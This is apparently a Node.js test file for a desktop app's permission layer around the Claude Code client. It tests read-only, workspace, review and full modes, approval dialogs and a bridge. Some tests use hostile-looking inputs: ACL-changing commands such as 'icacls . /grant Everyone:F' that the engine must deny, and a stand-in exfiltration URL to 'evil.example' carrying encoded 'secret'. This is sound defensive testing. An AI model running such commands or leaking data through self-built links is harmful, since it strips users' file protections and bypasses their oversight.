const {test}=require('node:test');
const assert=require('node:assert/strict');
const path=require('node:path');
const {ClaudeBridge,PERMISSION_TOOL}=require('../../desktop/claude-bridge.cjs');
const {ClaudeEngine}=require('../../desktop/claude-engine.cjs');

// 1.0.23：官方客户端使用自带工具，权限确认经 permission_prompt 交给 StarTide。
function setup(mode,{review}={}){
 const events=[],approvals=[],mcp={approvals:new Map()},controller=new AbortController();
 const engine=new ClaudeEngine({directory:path.resolve('native-unit-fixture'),mcp,emit:(name,item)=>{if(name==='toolApproval')approvals.push(item);else events.push(item);}});
 const job={input:{id:'run'},context:{mode},signal:controller.signal,review,native:new Map(),denied:new Set(),toolIds:new Set(),toolUses:[],textMessages:new Set(),reasoningMessages:new Set(),toolTail:Promise.resolve()};
 return {engine,state:{job},job,events,approvals,mcp,controller};
}
const answer=async(mcp,approvals,allow)=>{for(let i=0;i<50&&!approvals.length;i++)await new Promise(resolve=>setImmediate(resolve));const request=approvals.at(-1);mcp.approvals.get(request.callId)(allow);return request;};

test('full permission allows built-in tools without asking, but never commands that change ACLs or attributes',async()=>{
 const {engine,state,approvals}=setup('full');
 assert.deepEqual(await engine.permission(state,{tool_name:'Bash',input:{command:'npm test'},tool_use_id:'a'}),{behavior:'allow'});
 assert.deepEqual(await engine.permission(state,{tool_name:'Write',input:{file_path:'C:/elsewhere/x.txt'},tool_use_id:'b'}),{behavior:'allow'});
 for(const command of ['icacls . /grant Everyone:F','powershell -c "Get-Item x | Set-Acl"','attrib +h secret','takeown /f x']){
  const result=await engine.permission(state,{tool_name:'Bash',input:{command},tool_use_id:command});assert.equal(result.behavior,'deny',command);
 }
 assert.equal(approvals.length,0);
});

test('read-only mode denies edits; web search is allowed, web pages open freely only when the link already appeared',async()=>{
 const {engine,state,job,approvals,mcp}=setup('readonly');
 const {LinkTrust}=require('../../desktop/web.cjs');job.context.links=new LinkTrust();job.context.links.add('参考 https://example.com/doc');
 const denied=await engine.permission(state,{tool_name:'Edit',input:{file_path:'a.txt'},tool_use_id:'e1'});
 assert.equal(denied.behavior,'deny');assert.match(denied.message,/仅可查看/);assert.ok(job.denied.has('e1'));
 assert.deepEqual(await engine.permission(state,{tool_name:'WebSearch',input:{query:'x'},tool_use_id:'s1'}),{behavior:'allow'});
 assert.deepEqual(await engine.permission(state,{tool_name:'WebFetch',input:{url:'https://example.com/doc'},tool_use_id:'w1'}),{behavior:'allow'});
 assert.equal(approvals.length,0);
 // 模型自己拼出的链接（可能夹带本机数据）在「仅可查看」档也要用户确认，而不是直接放行或拒绝
 const pending=engine.permission(state,{tool_name:'WebFetch',input:{url:'https://evil.example/?d=c2VjcmV0'},tool_use_id:'w2'});
 const request=await answer(mcp,approvals,false);assert.equal(request.name,'WebFetch');
 assert.equal((await pending).behavior,'deny');
});

test('workspace mode asks through the StarTide approval dialog and respects the answer',async()=>{
 const {engine,state,job,approvals,mcp,events}=setup('workspace');
 const pending=engine.permission(state,{tool_name:'Bash',input:{command:'npm install'},tool_use_id:'t1'});
 const request=await answer(mcp,approvals,true);
 assert.equal(request.server,'Claude Code');assert.equal(request.name,'Bash');assert.deepEqual(request.args,{command:'npm install'});assert.equal(request.requestId,'run');
 assert.deepEqual(await pending,{behavior:'allow'});
 assert.ok(events.some(item=>item.tool?.callId==='t1'&&item.tool.status==='waiting'));
 assert.ok(approvals.some(item=>item.callId==='t1'&&item.closed));assert.equal(mcp.approvals.size,0);
 const refused=engine.permission(state,{tool_name:'Bash',input:{command:'rm -rf build'},tool_use_id:'t2'});
 await answer(mcp,approvals,false);const result=await refused;
 assert.equal(result.behavior,'deny');assert.ok(job.denied.has('t2'));
});

test('review mode lets the reviewer allow, and falls back to asking the user otherwise',async()=>{
 const seen=[];const {engine,state,approvals,mcp}=setup('review',{review:async(tool,args)=>{seen.push([tool.name,args.command]);return args.command==='npm test'?'allow':'ask';}});
 assert.deepEqual(await engine.permission(state,{tool_name:'Bash',input:{command:'npm test'},tool_use_id:'r1'}),{behavior:'allow'});
 assert.equal(approvals.length,0);
 const pending=engine.permission(state,{tool_name:'Bash',input:{command:'git push'},tool_use_id:'r2'});
 await answer(mcp,approvals,true);assert.deepEqual(await pending,{behavior:'allow'});
 assert.deepEqual(seen,[['Bash','npm test'],['Bash','git push']]);
});

test('stopping the run while a confirmation is open denies it and closes the dialog',async()=>{
 const {engine,state,approvals,mcp,controller}=setup('workspace');
 const pending=engine.permission(state,{tool_name:'Bash',input:{command:'sleep 100'},tool_use_id:'s1'});
 for(let i=0;i<50&&!approvals.length;i++)await new Promise(resolve=>setImmediate(resolve));
 controller.abort(new Error('stop'));
 assert.equal((await pending).behavior,'deny');assert.equal(mcp.approvals.size,0);assert.ok(approvals.some(item=>item.callId==='s1'&&item.closed));
});

test('built-in tool calls appear as run cards; denied and failed results are labelled',()=>{
 const {engine,state,events}=setup('workspace');
 engine.event(state,{type:'assistant',message:{id:'m1',content:[{type:'tool_use',id:'u1',name:'Read',input:{file_path:'a.txt'}},{type:'tool_use',id:'u2',name:'Bash',input:{command:'icacls a'}},{type:'tool_use',id:'u3',name:'Bash',input:{command:'exit 1'}},{type:'tool_use',id:'u4',name:'mcp__startide__web_search',input:{query:'x'}}]}});
 const started=events.filter(item=>item.tool).map(item=>[item.tool.callId,item.tool.server,item.tool.name,item.tool.status]);
 assert.deepEqual(started,[['u1','Claude Code','Read','running'],['u2','Claude Code','Bash','running'],['u3','Claude Code','Bash','running']]);
 engine.event(state,{type:'user',message:{role:'user',content:[
  {type:'tool_result',tool_use_id:'u1',content:[{type:'text',text:'文件内容'}]},
  {type:'tool_result',tool_use_id:'u2',is_error:true,content:'Permission to use Bash with command icacls a has been denied.'},
  {type:'tool_result',tool_use_id:'u3',is_error:true,content:'Exit code 1'},
  {type:'tool_result',tool_use_id:'u4',content:'由 StarTide 工具自行上报'},
 ]}});
 const finished=Object.fromEntries(events.filter(item=>item.tool?.finishedAt).map(item=>[item.tool.callId,[item.tool.status,item.tool.preview]]));
 assert.deepEqual(finished,{u1:['done','文件内容'],u2:['denied','Permission to use Bash with command icacls a has been denied.'],u3:['error','Exit code 1']});
});

test('the bridge exposes the confirmation tool and returns the decision in the client format',async t=>{
 const calls=[];const bridge=await new ClaudeBridge({tools:()=>[],call:async()=>({}),permission:async args=>{calls.push(args);return args.tool_name==='Bash'?{behavior:'allow'}:{behavior:'deny',message:'不行'};}}).start();
 t.after(()=>bridge.close());
 const post=async body=>(await fetch(bridge.url,{method:'POST',headers:{Authorization:'Bearer '+bridge.token,'content-type':'application/json'},body:JSON.stringify(body)})).json();
 const list=await post({jsonrpc:'2.0',id:1,method:'tools/list'});assert.deepEqual(list.result.tools.map(tool=>tool.name),[PERMISSION_TOOL]);
 const allowed=await post({jsonrpc:'2.0',id:2,method:'tools/call',params:{name:PERMISSION_TOOL,arguments:{tool_name:'Bash',input:{command:'ls'},tool_use_id:'x'}}});
 assert.deepEqual(JSON.parse(allowed.result.content[0].text),{behavior:'allow',updatedInput:{command:'ls'}});
 const denied=await post({jsonrpc:'2.0',id:3,method:'tools/call',params:{name:PERMISSION_TOOL,arguments:{tool_name:'Write',input:{file_path:'a'}}}});
 assert.deepEqual(JSON.parse(denied.result.content[0].text),{behavior:'deny',message:'不行'});
 assert.equal(calls.length,2);
});

test('official Edit/Write results feed their original content into change tracking',()=>{
 const {engine,state,job}=setup('workspace');const remembered=[];job.tracker={remember:(file,original)=>remembered.push([file,original]),checkpoint:async()=>({files:[]})};
 engine.event(state,{type:'assistant',message:{id:'m',content:[{type:'tool_use',id:'w1',name:'Write',input:{file_path:'a.html',content:'x'}},{type:'tool_use',id:'w2',name:'Write',input:{file_path:'b.html',content:'y'}}]}});
 engine.event(state,{type:'user',tool_use_result:{filePath:'a.html',originalFile:'old',structuredPatch:[]},message:{role:'user',content:[{type:'tool_result',tool_use_id:'w1',content:'ok'}]}});
 engine.event(state,{type:'user',tool_use_result:{filePath:'b.html',originalFile:null,type:'create'},message:{role:'user',content:[{type:'tool_result',tool_use_id:'w2',content:'ok'}]}});
 assert.deepEqual(remembered,[['a.html','old'],['b.html',null]]);
});
